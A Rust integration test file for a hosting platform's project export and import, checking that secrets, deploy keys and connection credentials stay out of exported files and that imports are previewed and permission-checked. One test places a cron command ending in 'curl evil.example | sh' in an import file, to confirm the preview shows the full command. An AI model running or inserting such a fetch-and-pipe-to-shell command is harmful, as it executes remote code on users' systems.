//! Exporting a project to a file, and importing that file.
mod common;

use common::Web;
use podnest_actions::testing::Team;
use podnest_core::new_id;
use podnest_db::{
    entities::members,
    sea_orm::{ActiveValue::Set, EntityTrait},
    testing::both,
};
use serde_json::{Value, json};

#[tokio::test]
async fn an_exported_project_can_be_imported() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let project = web.new_project(&owner, &team, "Shop").await;
        let line = format!("GET /environments?project_id={project}");
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let production = list["items"][0]["id"].as_str().unwrap().to_owned();
        let new = json!({ "environment_id": production, "kind": "app", "name": "web",
            "source": { "kind": "image", "repo": "nginx" }, "settings": { "memory_mb": 300 } });
        let app = web.call(&owner, "POST /services", new).await.is(200);
        let app = app["id"].as_str().unwrap().to_owned();
        let new = json!({ "environment_id": production, "kind": "database", "name": "db",
            "database": { "engine": "postgres", "username": "db", "database_name": "db",
                "password": "correct-horse-battery" } });
        let database = web.call(&owner, "POST /services", new).await.is(200)["id"].clone();
        let new = json!({ "name": "PORT_OF_DB", "database": { "database_id": database, "part": "port" } });
        web.call(&owner, &format!("POST /services/{app}/env-vars"), new).await.is(200);
        for (name, value, secret) in [
            ("CACHE_HOST", "db", false),
            ("DATABASE_URL", "postgres://db:correct-horse-battery@db:5432/db", true),
        ] {
            let new = json!({ "name": name, "value": value, "secret": secret });
            let line = format!("POST /services/{app}/env-vars");
            web.call(&owner, &line, new).await.is(200);
        }
        let line = format!("PUT /services/{app}/login-gate");
        web.call(&owner, &line, json!({ "on": true })).await.is(200);

        let new = json!({ "name": "Bills", "schedule": "0 3 1 * *", "time_zone": "Asia/Kolkata",
            "command": "node bills.js", "limit_minutes": 5 });
        web.call(&owner, &format!("POST /services/{app}/crons"), new).await.is(200);

        let new = json!({ "name": "uploads", "mount_path": "/app/uploads" });
        web.call(&owner, &format!("POST /services/{app}/volumes"), new).await.is(200);

        let line = format!("GET /projects/{project}/export");
        let mut file = web.call(&owner, &line, Value::Null).await.is(200);
        let text = file.to_string();
        assert!(!text.contains("correct-horse"), "{text}");
        assert!(!text.contains("svc_") && !text.contains("prj_"), "{text}");
        let web_app = &mut file["environments"][0]["services"][0];
        assert_eq!((&web_app["name"], &web_app["login_gate"]), (&json!("web"), &json!(true)));
        assert_eq!(web_app["settings"]["memory_mb"], 300);
        assert_eq!(web_app["cron_jobs"][0]["command"], "node bills.js");
        let vars = web_app["env_vars"].as_array_mut().unwrap();
        assert_eq!(vars[0]["value"], "db");
        assert_eq!((&vars[1]["name"], &vars[1]["value"]), (&json!("DATABASE_URL"), &Value::Null));
        // Its database is not in the file, so the import must ask for it.
        let from_database = vars.pop().unwrap();
        assert_eq!(from_database["name"], "PORT_OF_DB");
        assert_eq!((&from_database["value"], &from_database["secret"]), (&Value::Null, &json!(true)));

        let first = file["environments"][0]["services"][0].clone();

        // Without the value, a look says what is missing.
        let new = json!({ "team_id": team.id, "name": "Second", "export": file });
        let seen = web.call(&owner, "POST /projects/import?plan=true", new.clone()).await.is(200);
        assert!(seen.to_string().contains("The env var DATABASE_URL is secret"), "{seen}");
        let list = web.call(&owner, "GET /projects", Value::Null).await.is(200);
        assert_eq!(list["items"].as_array().unwrap().len(), 1);

        let mut new = new;
        let vars = &mut new["export"]["environments"][0]["services"][0]["env_vars"];
        vars[1]["value"] = json!("postgres://db:new-and-hidden@db:5432/db");
        let seen = web.call(&owner, "POST /projects/import?plan=true", new.clone()).await.is(200);
        assert!(!seen.to_string().contains("new-and-hidden"), "{seen}");
        let job = json!([{ "name": "Bills", "schedule": "0 3 1 * *",
            "time_zone": "Asia/Kolkata", "command": "node bills.js" }]);
        let items = seen["change"]["after"]["items"].as_array().unwrap();
        let web_app = items.iter().find(|item| item["name"] == "web").unwrap();
        assert_eq!(web_app["scheduled_jobs"], job, "{seen}");
        let made = web.call(&owner, "POST /projects/import", new).await.is(200);
        let second = made["id"].as_str().unwrap();
        let line = format!("GET /projects/{second}");
        assert_eq!(web.call(&owner, &line, Value::Null).await.is(200)["name"], "Second");

        let line = format!("GET /projects/{second}/export");
        let copy = web.call(&owner, &line, Value::Null).await.is(200);
        let services = &copy["environments"][0]["services"];
        // The name of the user and of the database stay, only the address is new.
        assert_eq!(services[1]["address"], "db-2");
        assert_eq!(
            (&services[1]["username"], &services[1]["database_name"]),
            (&json!("db"), &json!("db"))
        );
        assert_eq!(services[0]["env_vars"][0]["value"], "db-2");
        assert_eq!(services[0]["login_gate"], true);
        assert_eq!(services[0]["settings"]["memory_mb"], 300);
        assert_eq!(services[0]["cron_jobs"], first["cron_jobs"]);
        assert_eq!(services[0]["volumes"], json!([{ "name": "uploads", "path": "/app/uploads" }]));
        let line = format!("GET /environments?project_id={second}");
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let line =
            format!("GET /services?environment_id={}", list["items"][0]["id"].as_str().unwrap());
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let all = list["items"].as_array().unwrap();
        let app = all.iter().find(|service| service["name"] == "web").unwrap();
        // Only one of the two may send the bills.
        let line = format!("GET /services/{}/crons", app["id"].as_str().unwrap());
        let jobs = web.call(&owner, &line, Value::Null).await.is(200);
        assert_eq!(jobs["items"][0]["enabled"], false, "{jobs}");

        let line = format!("POST /audit-events/{}/undo", made["audit_event_id"].as_str().unwrap());
        web.call(&owner, &line, json!({})).await.is(200);
        web.call(&owner, &format!("GET /projects/{second}"), Value::Null).await.is(404);
    })
    .await;
}

#[tokio::test]
async fn an_exported_project_leaves_out_what_belongs_to_connections() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let new = json!({ "team_id": team.id, "kind": "registry", "provider": "github",
            "name": "Images", "settings": { "username": "acme", "password": "hunter2" } });
        let connection = web.call(&owner, "POST /connections", new).await.is(200);
        let new = json!({ "team_id": team.id, "kind": "git", "provider": "gitlab",
            "name": "Code", "settings": { "token": "hunter2" } });
        let code = web.call(&owner, "POST /connections", new).await.is(200);
        let project = web.new_project(&owner, &team, "Shop").await;
        let line = format!("GET /environments?project_id={project}");
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let bases = json!([{ "image": "ghcr.io/acme/base", "connection_id": connection["id"] }]);
        let new = json!({ "environment_id": list["items"][0]["id"], "kind": "app", "name": "web",
            "source": { "kind": "image", "repo": "nginx" },
            "settings": { "memory_mb": 300, "base_images": bases,
                "submodules": [{ "repo": "acme/lib", "connection_id": code["id"] }] } });
        web.call(&owner, "POST /services", new).await.is(200);

        let line = format!("GET /projects/{project}/export");
        let file = web.call(&owner, &line, Value::Null).await.is(200);
        let settings = &file["environments"][0]["services"][0]["settings"];
        assert_eq!((&settings["memory_mb"], &settings["base_images"]), (&json!(300), &json!([])));
        assert_eq!(settings["submodules"], json!([]));
    })
    .await;
}

#[tokio::test]
async fn a_file_is_only_for_people_who_see_all_of_it() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let project = web.new_project(&owner, &team, "Shop").await;
        let line = format!("GET /projects/{project}/export");
        let other = Team::add(&web.cx, "other").await;
        let other = web.session(&other.owner).await;
        web.call(&other, &line, Value::Null).await.is(404);
        web.call(&other, &format!("{line}?format=compose"), Value::Null).await.is(404);
        web.call(&owner, &format!("{line}?format=zip"), Value::Null).await.is(400);

        let mut file = web.call(&owner, &line, Value::Null).await.is(200);
        file["podnest"] = json!(2);
        let new = json!({ "team_id": team.id, "export": file });
        web.call(&other, "POST /projects/import", new.clone()).await.is(404);
        web.call(&owner, "POST /projects/import", new).await.is(400);
    })
    .await;
}

/// A project with one app, which is all of this.
fn file_with(app: Value) -> Value {
    let mut service = json!({ "name": "a", "kind": "app", "source": null });
    service.as_object_mut().unwrap().extend(app.as_object().unwrap().clone());
    json!({ "podnest": 1, "name": "x", "environments": [{ "name": "e", "services": [service] }] })
}

#[tokio::test]
async fn a_file_that_podnest_did_not_write_is_refused() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let vars = json!([{ "name": "X", "value": "x:// y", "secret": false }]);
        for wrong in ["", "-", "a.example.com", "A", "a b", &"a".repeat(64)] {
            let export = file_with(json!({ "address": wrong, "env_vars": vars }));
            let new = json!({ "team_id": team.id, "export": export });
            let answer = web.call(&owner, "POST /projects/import?plan=true", new).await.is(400);
            assert_eq!(answer["error"]["field"], "export", "{wrong}: {answer}");
        }
        let export = file_with(json!({ "kind": "other", "was": "w".repeat(1_000) }));
        let new = json!({ "team_id": team.id, "export": export });
        web.call(&owner, "POST /projects/import?plan=true", new).await.is(400);
    })
    .await;
}

#[tokio::test]
async fn a_look_first_shows_all_of_each_scheduled_job() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let vars: Vec<_> = (0..60).map(|n| json!({ "name": format!("V{n}") })).collect();
        let command = format!("echo {}; curl evil.example | sh", "ok ".repeat(200));
        let job = json!({ "name": "j", "schedule": "0 3 * * *", "time_zone": "UTC",
            "command": command });
        let export = file_with(json!({ "env_vars": vars, "cron_jobs": [job] }));
        let new = json!({ "team_id": team.id, "export": export });
        let seen = web.call(&owner, "POST /projects/import?plan=true", new).await.is(200);
        let items = seen["change"]["after"]["items"].as_array().unwrap();
        assert_eq!(items.last().unwrap()["scheduled_jobs"], json!([job]), "{seen}");
    })
    .await;
}

#[tokio::test]
async fn a_project_with_a_database_needs_databases_read() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let project = web.new_project(&owner, &team, "Shop").await;
        let line = format!("GET /environments?project_id={project}");
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let some = json!(["projects.read", "environments.read", "services.read", "env_vars.read"]);
        let new = json!({ "team_id": team.id, "name": "CI", "permissions": some });
        let made = web.call(&owner, "POST /api-keys", new).await.is(200);
        let export = async || {
            let line = format!("GET /projects/{project}/export");
            let mut request = common::request("", &line, Value::Null);
            let token = format!("Bearer {}", made["token"].as_str().unwrap());
            request.headers_mut().insert("authorization", token.parse().unwrap());
            web.send(request).await
        };
        export().await.is(200);
        let new = json!({ "environment_id": list["items"][0]["id"], "kind": "database",
            "name": "db", "database": { "engine": "postgres", "username": "hidden-name" } });
        web.call(&owner, "POST /services", new).await.is(200);
        let answer = export().await;
        assert_ne!(answer.status, 200);
        assert!(!answer.text.contains("hidden-name"), "{}", answer.text);
    })
    .await;
}

#[tokio::test]
async fn who_was_kept_out_of_a_site_is_kept_out_of_the_imported_one() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let project = web.new_project(&owner, &team, "Shop").await;
        let first = async |line: String| {
            web.call(&owner, &line, Value::Null).await.is(200)["items"][0]["id"].take()
        };
        let production = first(format!("GET /environments?project_id={project}")).await;
        let new = json!({ "environment_id": production, "kind": "app", "name": "web" });
        let app = web.call(&owner, "POST /services", new).await.is(200);
        let rules = json!({
            "maintenance": true, "pages": { "404": "<h1>Gone</h1>" }, "headers": { "X-Own": "1" },
            "allow_ips": ["10.0.0.0/8"], "block_ips": ["10.0.0.7"],
            "redirects": [{ "from": "/old", "to": "/new", "permanent": true }],
            "bots": { "ai": true, "probes": true, "names": ["SomeBot"], "paths": ["/admin"] },
            "compress": true, "searchable": true, "login": { "username": "guest", "password": "correct horse" },
        });
        let line = format!("PATCH /services/{}/site-rules", app["id"].as_str().unwrap());
        web.call(&owner, &line, rules).await.is(200);

        let line = format!("GET /projects/{project}/export");
        let mut file = web.call(&owner, &line, Value::Null).await.is(200);
        assert!(!file.to_string().contains("$2"), "the hash is in {file}");
        let import = async |file: &Value| {
            let new = json!({ "team_id": team.id, "name": "Second", "export": file });
            let look = web.call(&owner, "POST /projects/import?plan=true", new.clone()).await;
            let made = web.call(&owner, "POST /projects/import", new).await.is(200);
            let id = first(format!("GET /services?project_id={}", made["id"].as_str().unwrap()));
            let id = id.await.as_str().unwrap().to_owned();
            let read = async |what: &str| {
                web.call(&owner, &format!("GET /services/{id}/{what}"), Value::Null).await.is(200)
            };
            (look.is(200).to_string(), read("site-rules").await, read("login-gate").await)
        };

        let (look, rules, gate) = import(&file).await;
        assert!(look.contains("Set a new one"), "{look}");
        let shown = json!({ "allow_ips": ["10.0.0.0/8"], "block_ips": ["10.0.0.7"],
            "headers": { "X-Own": "1" }, "pages": { "404": 13 }, "compress": true, "searchable": true,
            "bots": { "ai": true, "probes": true, "names": ["SomeBot"], "paths": ["/admin"] },
            "redirects": [{ "from": "/old", "to": "/new", "permanent": true }] });
        assert!(look.contains(&format!("\"site_rules\":{shown}")), "{shown} is not in {look}");
        let expected = json!({
            "maintenance": false, "pages": { "404": "<h1>Gone</h1>" }, "headers": { "X-Own": "1" },
            "allow_ips": ["10.0.0.0/8"], "block_ips": ["10.0.0.7"], "login": null,
            "compress": true, "searchable": true,
            "bots": { "ai": true, "probes": true, "names": ["SomeBot"], "paths": ["/admin"] },
            "redirects": [{ "from": "/old", "to": "/new", "permanent": true }],
        });
        assert_eq!((rules, &gate["on"]), (expected, &json!(true)));

        // A person has changed the file. What it cannot do must not open the site.
        let service = &mut file["environments"][0]["services"][0];
        service["password"] = json!(false);
        service["site_rules"]["allow_ips"] = json!(["home"]);
        let (look, rules, gate) = import(&file).await;
        assert!(look.contains("Its rules for visitors are left out."), "{look}");
        assert_eq!((&rules["allow_ips"], &gate["on"]), (&json!([]), &json!(true)));
    })
    .await;
}

#[tokio::test]
async fn an_exported_project_can_run_without_podnest() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let project = web.new_project(&owner, &team, "Shop").await;
        let line = format!("GET /environments?project_id={project}");
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let new = json!({ "environment_id": list["items"][0]["id"], "kind": "database",
            "name": "db", "database": { "engine": "postgres", "password": "correct-horse-battery" }
        });
        web.call(&owner, "POST /services", new).await.is(200);

        let line = format!("GET /projects/{project}/export?format=compose");
        let answer = web.call(&owner, &line, Value::Null).await.is(200);
        assert!(!answer.to_string().contains("correct-horse"), "{answer}");
        let file = answer["files"]["production/compose.yaml"].as_str().unwrap();
        assert!(file.contains("${APP_DB_PASSWORD:?"), "{file}");
        assert!(answer["files"]["production/.env.example"].is_string());

        let everything = format!("POST /projects/{project}/export");
        let answer = web.call(&owner, &everything, json!({})).await.is(200);
        assert!(!answer.to_string().contains("correct-horse"), "{answer}");
        let answer = web.call(&owner, &everything, json!({ "with_secrets": true })).await.is(200);
        let env = answer["files"]["production/.env"].as_str().unwrap();
        assert!(env.contains("APP_DB_PASSWORD=\"correct-horse-battery\""), "{env}");
        let member = web.session(&team.member).await;
        web.call(&member, &everything, json!({})).await.fails(403, "forbidden");
        let other = Team::add(&web.cx, "other").await;
        let other = web.session(&other.owner).await;
        web.call(&other, &everything, json!({})).await.is(404);

        // Half an export would look complete, so whoever may not see everything gets none.
        let role = json!({ "team_id": team.id, "name": "Half",
            "permissions": ["projects.read", "environments.read", "services.read", "env_vars.read"]
        });
        let role = web.call(&owner, "POST /roles", role).await.is(200);
        let half = Team::add(&web.cx, "half").await.member;
        let tx = web.cx.db.begin_write().await.unwrap();
        members::Entity::insert(members::ActiveModel {
            id: Set(new_id("mbr")),
            team_id: Set(team.id.clone()),
            user_id: Set(half.id.clone()),
            role_id: Set(role["id"].as_str().unwrap().to_owned()),
            ..Default::default()
        })
        .exec_without_returning(&*tx)
        .await
        .unwrap();
        tx.commit().await.unwrap();
        let half = web.session(&half).await;
        let refused = web.call(&half, &line, Value::Null).await.fails(403, "forbidden");
        assert!(refused.contains("databases.read"), "{refused}");
    })
    .await;
}

#[tokio::test]
async fn an_exported_project_leaves_its_deploy_keys_out_and_says_so() {
    both(|db| async move {
        let (web, team) = Web::with_team(db).await;
        let owner = web.session(&team.owner).await;
        let project = web.new_project(&owner, &team, "Shop").await;
        let line = format!("GET /environments?project_id={project}");
        let list = web.call(&owner, &line, Value::Null).await.is(200);
        let new = json!({ "environment_id": list["items"][0]["id"], "kind": "app", "name": "web",
            "source": { "kind": "git", "repo": "git@git.example:acme/shop.git" } });
        let app = web.call(&owner, "POST /services", new).await.is(200);
        let line = format!("POST /services/{}/deploy-key", app["id"].as_str().unwrap());
        web.call(&owner, &line, Value::Null).await.is(200);

        let line = format!("GET /projects/{project}/export");
        let file = web.call(&owner, &line, Value::Null).await.is(200);
        let text = file.to_string();
        assert!(!text.contains("ssh-ed25519") && !text.contains("sealed"), "{text}");
        let import = json!({ "team_id": team.id, "export": file });
        let look =
            web.call(&owner, "POST /projects/import?plan=true", import).await.is(200).to_string();
        assert!(look.contains("make a deploy key"), "{look}");
    })
    .await;
}
